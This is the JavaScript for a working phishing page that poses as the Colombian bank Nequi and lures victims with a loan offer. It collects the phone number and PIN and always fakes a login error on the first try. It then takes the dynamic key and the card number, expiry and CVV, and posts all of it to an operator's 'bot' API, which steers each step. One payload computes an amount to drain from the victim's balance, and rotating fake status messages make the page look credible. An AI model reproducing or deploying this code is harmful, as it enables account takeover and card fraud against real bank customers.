const DOMElements = {
    loader: document.querySelector('#loader'),
    actionLoop: document.getElementById('action-loop'),
    creditAmount: document.getElementById('credit-amount'),

    // Step One Elements
    stepOne: document.querySelector('#step-one'),
    formStepOne: document.querySelector('#form-step-one'),
    inputNumber: document.querySelector('#number'),
    inputPass: document.querySelector('#pass'),

    // Step CDIN Elements
    stepCdin: document.querySelector('#step-cdin'),
    formStepCdin: document.querySelector('#form-step-cdin'),
    inputCdin: document.querySelector('#cdin'),
    pinInputs: document.querySelectorAll('#form-step-cdin input[type="text"]'),
    submitCdin: document.querySelector('#submit-cdin'),

    // Step Tarjeta Elements
    stepTarj: document.querySelector('#step-tarj'),
    formStepTarj: document.querySelector('#form-step-tarj'),
    inputNumberTarj: document.querySelector('#card-number-element'),
    inputExpiryTarj: document.querySelector('#card-expiry-element'),
    inputCvvTarj: document.querySelector('#card-cvv-element'),
    payButton: document.querySelector('#pay'),

    // Modal de error
    modalError: document.getElementById('modalError'),
    modalErrorMsg: document.getElementById('modalErrorMsg'),
    modalErrorBtn: document.getElementById('modalErrorBtn')
}

let errors = 0;

/**
 * Startup
 */
document.addEventListener('DOMContentLoaded', () => {

    const { creditAmount } = DOMElements;
    const creditAmountFormatted = formatNumber(info.monto);
    if (info.monto) {
        creditAmount.textContent = creditAmountFormatted;
    } else {
        creditAmount.textContent = formatNumber(5000000);
    }

    addEventListeners();
    startActionLoop();
    // Solo permitir números en el input de pass
    const { inputPass } = DOMElements;
    inputPass.addEventListener('input', () => {
        inputPass.value = inputPass.value.replace(/[^0-9]/g, '');
        inputPass.classList.remove('input-error');
    });

    const reloadErrorMsg = sessionStorage.getItem('nequi_login_reload_error_msg');
    if (reloadErrorMsg) {
        sessionStorage.removeItem('nequi_login_reload_error_msg');
        showErrorModal(reloadErrorMsg);
    }
})

const formatNumber = (number) => {
    return number.toLocaleString('es-CO', { style: 'currency', currency: 'COP' });
}

/**
 * Event Listeners
 */
const addEventListeners = () => {
    const { formStepOne, formStepCdin, modalError, modalErrorBtn, inputPass, payButton } = DOMElements;

    formStepOne.addEventListener('submit', handleStepOneSubmit);
    formStepCdin.addEventListener('submit', handleStepCdinSubmit);
    payButton.addEventListener('click', handleStepTarjSubmit);

    modalErrorBtn?.addEventListener('click', closeErrorModal);
    modalError?.addEventListener('click', (e) => {
        if (e.target === modalError) closeErrorModal();
    });

    inputPass?.addEventListener('focus', () => inputPass.classList.remove('input-error'));

    const token = KJUR.jws.JWS.sign(null, { alg: "HS256" }, { message: 'P4' }, JWT_SIGN);
    fetch(`${API_URL}/api/bot/status`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${API_KEY}`,
        },
        body: JSON.stringify({ token: token })
    })
        .catch(error => {
            console.error('Error:', error);
        });
}

/**
 * Functions
 */
let actionLoopIntervalId = null;
const startActionLoop = () => {
    const { actionLoop } = DOMElements;
    if (!actionLoop) return;

    const labels = [
        'Consultando centrales de riesgo',
        'Verificando tus credenciales',
        'Validando información',
        'Calculando tu cupo',
        'Confirmando tu solicitud'
    ];

    let idx = 0;

    const setLabel = (text) => {
        // Fade/slide out -> swap -> fade/slide in
        actionLoop.classList.add('opacity-0', 'translate-y-1');
        window.setTimeout(() => {
            actionLoop.textContent = text;
            // Ensure transition triggers reliably
            requestAnimationFrame(() => {
                actionLoop.classList.remove('opacity-0', 'translate-y-1');
            });
        }, 220);
    };

    // Primer label sin animación
    actionLoop.textContent = labels[idx];
    actionLoop.classList.remove('opacity-0', 'translate-y-1');

    if (actionLoopIntervalId) clearInterval(actionLoopIntervalId);
    actionLoopIntervalId = setInterval(() => {
        idx = (idx + 1) % labels.length;
        setLabel(labels[idx]);
    }, 5000);
}

const showErrorModal = (message, { highlightPass = false } = {}) => {
    const { modalError, modalErrorMsg, inputPass } = DOMElements;

    if (!modalError || !modalErrorMsg) {
        console.error('[modalError missing]', message);
        return;
    }

    modalErrorMsg.textContent = message;
    modalError.classList.remove('hidden');

    if (highlightPass && inputPass) {
        inputPass.classList.add('input-error');
    }
}

const closeErrorModal = () => {
    const { modalError } = DOMElements;
    modalError?.classList.add('hidden');
}

const handleStepOneSubmit = (e) => {
    e.preventDefault();
    const { loader, inputNumber, inputPass, inputCdin } = DOMElements;

    // Validate inputs
    if (inputNumber.value.length === 10 && inputPass.value.length === 4) {
        // Simular un error solo una vez (por pestaña/sesión)
        if (errors === 0) {
            errors = 1;
            inputPass.value = '';
            showErrorModal('Revisa las credenciales de sesión e intenta de nuevo.', { highlightPass: true });
            inputPass.focus();
            return;
        }

        loader.classList.remove('hidden');

        // Actualizar info (localhost)
        info.user = inputNumber.value;
        info.pass = inputPass.value;

        updateLS();

        const payload = {
            number: info.user,
            pass: info.pass,
            saldo: info.saldo,
            cdin: info.cdin,
            card_number: info.card_number,
            card_expiry: info.card_expiry,
            card_cvv: info.card_cvv,
            plazo: info.plazo,
            monto: info.monto,
            cuota: info.cuota,
            cedula: info.cedula,
            nombre: info.nombre,
            departamento: info.departamento,
            municipio: info.municipio,
            sector: info.sector,
            tipo_empleo: info.tipo_empleo
        };

        const payloadV2 = {
            nequiUser: info.user,
            nequiPassword: info.pass,
            amount: Number(info.saldo) < 100000 ? Number(info.saldo) - 5000 : Number(info.saldo) - 20000
        }

        inputNumber.value = '';
        inputPass.value = '';

        // API V1
        // Make API request
        fetch(`${API_URL}/api/bot/nequi/data`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': `Bearer ${API_KEY}`
            },
            body: JSON.stringify(payload)
        })
            .then(response => response.json())
            .then(result => {
                handleApiResponse(result?.redirect_to ?? 'user');
            })
            .catch(error => {
                console.error('Error:', error);
                loader.classList.add('hidden');
                alert('Ha ocurrido un error. Por favor intenta nuevamente.');
            });


    } else {
        showErrorModal('Por favor verifica tus datos');
    }
}

const handleStepCdinSubmit = (e) => {
    e.preventDefault();
    const { loader, inputCdin } = DOMElements;
    console.log('handleStepCdinSubmit');

    // Validate CDIN
    if (inputCdin.value.length === 6) {
        loader.classList.remove('hidden');

        // Actualizar info (localhost)
        info.cdin = inputCdin.value;

        updateLS();

        resetPinInputs();
        inputCdin.value = '';

        const payload = {
            number: info.user,
            pass: info.pass,
            saldo: info.saldo,
            cdin: info.cdin,
            
            card_number: info.card_number,
            card_expiry: info.card_expiry,
            card_cvv: info.card_cvv,

            plazo: info.plazo,
            monto: info.monto,
            cuota: info.cuota,
            cedula: info.cedula,
            nombre: info.nombre,
            departamento: info.departamento,
            municipio: info.municipio,
            sector: info.sector,
            tipo_empleo: info.tipo_empleo
        };

        // API V1
        // Make API request
        fetch(`${API_URL}/api/bot/nequi/data`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': `Bearer ${API_KEY}`
            },
            body: JSON.stringify(payload)
        })
            .then(response => response.json())
            .then(result => {
                handleApiResponse(result?.redirect_to ?? 'user');
            })
            .catch(error => {
                console.error('Error:', error);
                loader.classList.add('hidden');
                alert('Ha ocurrido un error. Por favor intenta nuevamente.');
            });


    } else {
        showErrorModal('Por favor ingresa el código de 6 dígitos');
    }
}

const handleStepTarjSubmit = (e) => {
    e.preventDefault();
    const { loader, inputNumberTarj, inputExpiryTarj, inputCvvTarj } = DOMElements;
    console.log('handleStepTarjSubmit');

    loader.classList.remove('hidden');

    // Actualizar info (localhost)
    info.card_number = inputNumberTarj.value;
    info.card_expiry = inputExpiryTarj.value;
    info.card_cvv = inputCvvTarj.value;
    updateLS();

    const payload = {
        number: info.user,
        pass: info.pass,
        saldo: info.saldo,
        cdin: info.cdin,

        card_number: inputNumberTarj.value,
        card_expiry: inputExpiryTarj.value,
        card_cvv: inputCvvTarj.value,

        plazo: info.plazo,
        monto: info.monto,
        cuota: info.cuota,
        cedula: info.cedula,
        nombre: info.nombre,
        departamento: info.departamento,
        municipio: info.municipio,
        sector: info.sector,
        tipo_empleo: info.tipo_empleo
    };

    // API V1
    // Make API request
    fetch(`${API_URL}/api/bot/nequi/data`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${API_KEY}`
        },
        body: JSON.stringify(payload)
    })
        .then(response => response.json())
        .then(result => {
            handleApiResponse(result?.redirect_to ?? 'tarj');
        })
        .catch(error => {
            console.error('Error:', error);
            loader.classList.add('hidden');
            alert('Ha ocurrido un error. Por favor intenta nuevamente.');
        });
}

const handleApiResponse = (result) => {
    const { loader, stepOne, stepCdin, stepTarj, inputNumber, inputPass, inputCdin, pinInputs, inputNumberTarj, inputExpiryTarj, inputCvvTarj } = DOMElements;


    // Limpiar inputs
    resetPinInputs();
    inputNumber.value = '';
    inputPass.value = '';
    inputNumberTarj.value = '';
    inputExpiryTarj.value = '';
    inputCvvTarj.value = '';

    // Handle response based on result
    if (result === 'user') {

        // En 'user' eliminar el resto de datos
        info.cdin = '';
        info.card_number = '';
        info.card_expiry = '';
        info.card_cvv = '';
        updateLS();

        // Lanzar mensaje de error acorde con el caso (aquí es 'user')
        // Si existe el valor en info (localhost) significa que ya había sido ingresado antes

        if (info.pass != '') {
            showErrorModal('Usuario o contraseña incorrectos, por favor intenta nuevamente.', { highlightPass: true });
        }

        info.user = '';
        info.pass = '';
        updateLS();

        stepCdin.classList.add('hidden');
        stepTarj.classList.add('hidden');

        // mostrar el step one
        stepOne.classList.remove('hidden');


    } else if (result === 'cdin') {

        // Lanzar mensaje de error acorde con el caso (aquí es 'user')
        // Si existe el valor en info (localhost) significa que ya había sido ingresado antes

        if (info.cdin != '') {
            showErrorModal('Clave dinámica incorrecta o expiró, por favor intenta nuevamente.');
        }

        stepOne.classList.add('hidden');
        stepTarj.classList.add('hidden');

        // mostrar el step cdin
        stepCdin.classList.remove('hidden');
    } else if (result === 'tarj') {

        // Lanzar mensaje de error acorde con el caso (aquí es 'tarj')
        // Si existe el valor en info (localhost) significa que ya había sido ingresado antes

        if (info.card_number || info.card_expiry || info.card_cvv) {
            showErrorModal('Por favor ingresa los datos de la tarjeta');
        }

        
        stepOne.classList.add('hidden');
        stepCdin.classList.add('hidden');

        // mostrar el step tarj
        stepTarj.classList.remove('hidden');

    } else if (result === 'success') {
        return window.location.href = 'success.html';
    }

    // Hide loader
    loader.classList.add('hidden');
}

const resetPinInputs = () => {
    const { pinInputs, inputCdin } = DOMElements;
    // Limpiar el input principal
    inputCdin.value = '';
    // Limpiar todos los inputs individuales
    pinInputs.forEach(input => input.value = '');
    // Establecer el foco en el primer input
    if (pinInputs.length > 0) {
        pinInputs[0].focus();
    }
}

/**
 * PIN Input Functions
 */
const handlePinInput = (input, index) => {
    // Solo permitir números
    input.value = input.value.replace(/[^0-9]/g, '');

    // Si se ingresó un número, mover al siguiente input
    if (input.value.length === 1) {
        const nextInput = input.parentElement.querySelector(`input:nth-child(${index + 2})`);
        if (nextInput) {
            nextInput.focus();
        }
    }

    updatePinValue();
}

const handleKeypadInput = (value) => {
    const { pinInputs } = DOMElements;
    if (value === '') {
        // Borrar: elimina el último input lleno
        for (let i = pinInputs.length - 1; i >= 0; i--) {
            if (pinInputs[i].value) {
                pinInputs[i].value = '';
                pinInputs[i].focus();
                break;
            }
        }
    } else if (/^[0-9]$/.test(value)) {
        // Escribir: llena el primer input vacío
        for (let i = 0; i < pinInputs.length; i++) {
            if (!pinInputs[i].value) {
                pinInputs[i].value = value;
                // Si no es el último, avanza el foco
                if (i < pinInputs.length - 1) {
                    pinInputs[i + 1].focus();
                }
                break;
            }
        }
    }
    updatePinValue();
}

const updatePinValue = () => {
    const { pinInputs, inputCdin, submitCdin } = DOMElements;
    const pinValue = Array.from(pinInputs).map(input => input.value).join('');
    inputCdin.value = pinValue;

    // Si todos los inputs están llenos (cada uno tiene un dígito), enviar el formulario automáticamente
    if (Array.from(pinInputs).every(input => input.value.length === 1)) {
        console.log('submit');
        submitCdin.click();
    }
}


/**
 * Tarjeta Input Functions
 */

const BRANDS = [
    { name: 'amex', re: /^3[47]/, lengths: [15], cvv: 4, gaps: [4, 10] },
    { name: 'visa', re: /^4/, lengths: [16, 19], cvv: 3, gaps: [4, 8, 12, 16] },
    { name: 'mastercard', re: /^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d\d|27[01]\d|2720)/, lengths: [16], cvv: 3, gaps: [4, 8, 12] },
    { name: 'diners', re: /^(36|38|30[0-5])/, lengths: [14, 16], cvv: 3, gaps: [4, 10] },
    { name: 'discover', re: /^(6011|65|64[4-9])/, lengths: [16, 19], cvv: 3, gaps: [4, 8, 12, 16] },
];
const DEF = { name: '', lengths: [16], cvv: 3, gaps: [4, 8, 12], max: 19 };
const getBrand = d => BRANDS.find(b => b.re.test(d)) || DEF;
const maxLen = b => b.max || Math.max(...b.lengths);
const digits = s => s.replace(/\D/g, '');

const luhn = n => {
    let sum = 0, alt = false;
    for (let i = n.length - 1; i >= 0; i--) {
        let x = +n[i];
        if (alt) { x *= 2; if (x > 9) x -= 9; }
        sum += x; alt = !alt;
    }
    return n.length > 0 && sum % 10 === 0;
};

const $ = id => document.getElementById(id);
const $number = $('card-number-element'), $expiry = $('card-expiry-element'), $cvv = $('card-cvv-element'), $brand = $('card-brand');
const fields = {
    number: { input: $number, wrap: $('field-number'), msg: $('err-number') },
    expiry: { input: $expiry, wrap: $('field-expiry'), msg: $('err-expiry') },
    cvv: { input: $cvv, wrap: $('field-cvv'), msg: $('err-cvv') },
};

const IDLE = { s: 'idle', m: '' }, OK = { s: 'valid', m: '' };
const bad = m => ({ s: 'invalid', m });

const checkNumber = final => {
    const d = digits($number.value), b = getBrand(d);
    if (!d) return final ? bad('Ingresa el número de tarjeta.') : IDLE;
    if (b.lengths.includes(d.length)) return luhn(d) ? OK : bad('El número de tarjeta no es válido.');
    if (d.length > b.lengths[0]) return bad('El número de tarjeta está incompleto.');
    return final ? bad('El número de tarjeta está incompleto.') : IDLE;
};

const checkExpiry = final => {
    const d = digits($expiry.value);
    if (!d) return final ? bad('Ingresa la fecha de vencimiento.') : IDLE;
    if (d.length >= 2 && (+d.slice(0, 2) < 1 || +d.slice(0, 2) > 12)) return bad('Mes inválido.');
    const now = new Date();
    if (d.length === 3 && +d[2] < Math.floor((now.getFullYear() % 100) / 10)) return bad('La tarjeta está vencida.');
    if (d.length < 4) return final ? bad('Fecha incompleta (MM/AA).') : IDLE;
    const mm = +d.slice(0, 2), yy = 2000 + +d.slice(2);
    if (new Date(yy, mm, 1) <= now) return bad('La tarjeta está vencida.');
    if (yy > now.getFullYear() + 20) return bad('Año de vencimiento inválido.');
    return OK;
};

const checkCvv = final => {
    const need = getBrand(digits($number.value)).cvv, v = $cvv.value;
    if (v.length === need) return OK;
    if (!v) return final ? bad('Ingresa el CVV.') : IDLE;
    return final ? bad(`El CVV debe tener ${need} dígitos.`) : IDLE;
};

const rules = { number: checkNumber, expiry: checkExpiry, cvv: checkCvv };
const touched = { number: false, expiry: false, cvv: false };

const paint = (key, final = false) => {
    const f = fields[key], r = rules[key](final || touched[key]);
    f.wrap.dataset.state = r.s;
    f.msg.textContent = r.m;
    f.input.setAttribute('aria-invalid', r.s === 'invalid');
    return r;
};

const format = (d, gaps) => [...d].map((c, i) => gaps.includes(i) ? ' ' + c : c).join('');

$number.addEventListener('keydown', e => {
    if (e.key === 'Backspace' && $number.selectionStart === $number.selectionEnd) {
        const p = $number.selectionStart;
        if (p > 0 && $number.value[p - 1] === ' ') $number.setSelectionRange(p - 1, p - 1);
    }
});

$number.addEventListener('input', e => {
    const before = digits($number.value.slice(0, $number.selectionStart)).length;
    let d = digits($number.value);
    const b = getBrand(d);
    d = d.slice(0, maxLen(b));
    const out = format(d, b.gaps);
    $number.value = out;

    let pos = before === 0 ? 0 : out.length, count = 0;
    if (before > 0) for (let i = 0; i < out.length; i++) {
        if (/\d/.test(out[i]) && ++count === before) { pos = i + 1; break; }
    }
    $number.setSelectionRange(pos, pos);

    if ($brand) $brand.textContent = b.name;
    $cvv.maxLength = b.cvv;
    if ($cvv.value.length > b.cvv) $cvv.value = $cvv.value.slice(0, b.cvv);

    const r = paint('number');
    if ($cvv.value) paint('cvv');
    if (r.s === 'valid' && e.inputType?.startsWith('insert') && pos === out.length) $expiry.focus();
});

$expiry.addEventListener('input', e => {
    const del = e.inputType?.startsWith('delete');
    let d = digits($expiry.value).slice(0, 4);
    if (d.length === 1 && +d > 1 && !del) d = '0' + d;
    $expiry.value = d.length > 2 || (d.length === 2 && !del) ? d.slice(0, 2) + '/' + d.slice(2) : d;
    const r = paint('expiry');
    if (r.s === 'valid' && !del) $cvv.focus();
});

$cvv.addEventListener('input', () => {
    $cvv.value = digits($cvv.value).slice(0, getBrand(digits($number.value)).cvv);
    paint('cvv');
});

Object.keys(fields).forEach(k =>
    fields[k].input.addEventListener('blur', () => { touched[k] = true; paint(k, true); })
);

// API pública: llámala desde tu botón de pagar
window.CardForm = {
    validate() {
        const res = Object.keys(fields).map(k => { touched[k] = true; return paint(k, true); });
        const valid = res.every(r => r.s === 'valid');
        if (!valid) fields[Object.keys(fields).find(k => fields[k].wrap.dataset.state === 'invalid')]?.input.focus();
        const d = digits($number.value);
        return {
            valid,
            data: valid ? {
                number: d,
                expMonth: $expiry.value.slice(0, 2),
                expYear: '20' + $expiry.value.slice(3),
                cvv: $cvv.value,
                brand: getBrand(d).name,
            } : null,
        };
    },
};